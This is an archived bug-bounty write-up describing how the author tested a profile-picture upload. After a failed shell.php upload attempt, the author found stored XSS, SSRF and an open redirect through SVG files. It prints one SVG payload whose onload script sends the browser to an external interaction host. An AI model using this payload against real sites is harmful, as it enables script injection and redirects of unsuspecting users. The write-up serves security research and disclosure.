# Open Redirect via Image Upload

- **Source URL:** https://medium.com/@osamamohamed21212121/open-redirect-via-image-upload-bf6f87f8d447?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250716121857/https://medium.com/@osamamohamed21212121/open-redirect-via-image-upload-bf6f87f8d447
- **Fetched:** 2026-12-12
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/7262 (id 7262)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Open Redirect Via Image Upload

Hello, my name is Osama Mohammed, and I am a penetration tester and bug hunter.

Hi, welcome back to another blog. In this blog, we’re going to know how I found my (Open Redirect)in the external program. So, before starting, if you haven’t followed our medium account, do follow, guys. So without wasting time let’s get into the story of the (Open Redirect).

After thoroughly inspecting and exploring the website, I found the function responsible for changing the profile picture. This is one of my favorite functions because it can lead to the discovery of multiple vulnerabilities.

The first thing I attempted was uploading a `shell.php` file instead of a profile picture. However, I was unable to obtain a shell despite trying again and using every bypass technique I knew. In the end, I couldn’t succeed.

At that point, I didn’t give up. I took a few hours to rest due to my continuous efforts to get the shell.

Later, I tried uploading an image in SVG format, which was accepted by the website. This led me to consider four potential vulnerabilities: **XXE**, **Stored XSS**, **SSRF**, and **Open Redirect**.

I first attempted to find an **XXE** vulnerability but, unfortunately, I could not exploit it.

Then I focused on finding a **Stored XSS** vulnerability and was successful. You can find the report in my profile. :)

Next, I searched for an **SSRF** vulnerability and was also successful in finding it. You can find the report in my profile. :)

**Steps to find the vulnerability:** 

I uploaded an SVG image, intercepted the request, injected my payload,

```
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<svg onload="window.location='http://0vwsb0oeappr3l1za7as1agllcr3fy3n.oastify.com/'" xmlns="http://www.w3.org/2000/svg"></svg>
```
and completed the image upload process. Then I opened the image I had uploaded in a new tab.

And BOOOOOOOOOOOOOOOOOOM!

I successfully triggered **Open Redirect**.

Done

Thank you for watching.

“Don’t hesitate if you have any questions about anything.

I will leave my account for contact.

Follow me.”

***LinkedIn Profile :***
https://www.linkedin.com/in/osama-mohamed-b788b12b1/
